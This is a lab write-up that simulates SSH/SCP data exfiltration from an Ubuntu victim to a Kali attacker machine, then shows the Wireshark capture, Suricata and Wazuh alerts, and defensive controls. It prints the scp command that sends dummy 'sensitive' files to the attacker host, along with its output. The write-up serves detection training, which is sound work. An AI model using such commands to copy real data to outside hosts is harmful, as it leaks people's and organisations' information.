# Attack 02 — SSH/SCP Data Exfiltration

**MITRE ATT&CK:** T1048 (Exfiltration Over Alternative Protocol) | T1041 (Exfiltration Over C2 Channel)
**Tools:** SCP, OpenSSH
**Direction:** Ubuntu Desktop (victim) → Kali Linux (attacker)
**Suricata Alert:** `SSH Connection Detected`

---

## Objective

Simulate an insider threat or post-compromise scenario where an attacker (or malicious insider)
copies sensitive company files to an external machine via SSH/SCP — one of the most common
real-world data exfiltration methods.

---

## Pre-requisites

### Install SSH server on victim (Ubuntu Desktop)

```bash
sudo apt install openssh-server -y
sudo systemctl enable ssh
sudo systemctl start ssh
sudo systemctl status ssh
# Expected: active (running)
```

### Install SSH server on attacker (Kali) — to receive the file

```bash
sudo apt install openssh-server -y
sudo systemctl enable ssh
sudo systemctl start ssh
```

---

## Sensitive Files Created (Simulated Company Data)

```bash
mkdir ~/sensitive_data
echo "Confidential Company Data" > ~/sensitive_data/company.txt
echo "Employee Salaries" > ~/sensitive_data/salaries.txt
echo "Customer Database" > ~/sensitive_data/customers.txt
```

---

## Commands Used

### First Transfer — Authentication Fingerprint Established

```bash
scp ~/sensitive_data/company.txt kali@192.168.122.67:/home/kali/
```

**Output (from lab — first time):**
```
The authenticity of host '192.168.122.67 (192.168.122.67)' can't be established.
ED25519 key fingerprint is SHA256:EDZYltFav8b/K8A7x0lHSW+gtSFNgGwFqx1lwYhDJmw.
This key is not known by any other names
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.122.67' (ED25519) to the list of known hosts.
kali@192.168.122.67's password:
company.txt    100%    26    23.9KB/s    00:00
```

### Second Transfer — Repeated Exfiltration

```bash
scp ~/sensitive_data/company.txt kali@192.168.122.67:/home/kali/
```

**Output (from lab — second time, SSH key already trusted):**
```
kali@192.168.122.67's password:
company.txt    100%    26    54.4KB/s    00:00
```

---

## What This Simulates

This exact technique is used in:
- **Insider threat scenarios** — a disgruntled employee copying files before leaving
- **Post-compromise exfiltration** — attacker who gained SSH access copies data out
- **Supply chain attacks** — contractor with SSH access exfiltrates intellectual property

The SSH protocol encrypts the payload, but the **connection metadata** is fully visible:
source IP, destination IP, port 22, session timing, and data volume.

---

## Wireshark Evidence

**Filter:** `ssh`

**Result:** 28 packets displayed out of 2514 total

**Key captured frames:**
```
2108 → 192.168.122.80:22 → 192.168.122.67   SSH    Server: Protocol (SSH-2.0)
2140 → 192.168.122.80    → 192.168.122.67   SSHv2  Client: Protocol (SSH-2.0)
2142 → 192.168.122.67    → 192.168.122.80   SSHv2  Server: Protocol (SSH-2.0)
2145 → 192.168.122.80    → 192.168.122.67   SSHv2  Client: Key Exchange Init
2148 → 192.168.122.67    → 192.168.122.80   SSHv2  Server: Key Exchange Init
2149 → 192.168.122.80    → 192.168.122.67   SSHv2  Client: Elliptic Curve DH
2150 → 192.168.122.67    → 192.168.122.80   SSHv2  Server: Elliptic Curve DH
2151 → 192.168.122.80    → 192.168.122.67   SSHv2  Client: New Keys
2153 → 192.168.122.67    → 192.168.122.80   SSHv2  Server: Encrypted packet
```

**Server banner captured in plaintext:**
```
SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.15
```

Even though the file content is encrypted, the SSH version and OS fingerprint
are visible in plaintext during the protocol handshake — a key forensic indicator.

---

## Suricata Detection

**From fast.log (actual lab output):**
```
05/12/2026-23:29:48.956891  SSH Connection Detected  {TCP} 192.168.122.80:60058 -> 192.168.122.67:22
05/12/2026-23:29:48.957219  SSH Connection Detected  {TCP} 192.168.122.80:60058 -> 192.168.122.67:22
05/12/2026-23:32:04.180816  SSH Connection Detected  {TCP} 192.168.122.67:56652 -> 192.168.122.80:22
```

Multiple alerts fired per SCP transfer — confirming detection of every connection attempt.

---

## Wazuh Detection

**Event IDs captured:**
- `5501` — PAM Login session opened (T1078 — Valid Accounts)
- `5502` — PAM Login session closed
- `5402` — Successful sudo to ROOT (T1548.003)

---

## Defensive Notes

| Control | Effect |
|---|---|
| SSH key-only authentication | Prevents password-based SCP without key |
| SSH allowlist (AllowUsers) | Restricts which accounts can SCP |
| DLP (Data Loss Prevention) | Blocks outbound transfers of sensitive file patterns |
| Egress firewall rules | Block port 22 outbound to unknown IPs |
| SIEM alert on port 22 spike | Unusual SSH volume triggers SOC investigation |
| Session recording (Teleport) | Records all SSH commands and file transfers |
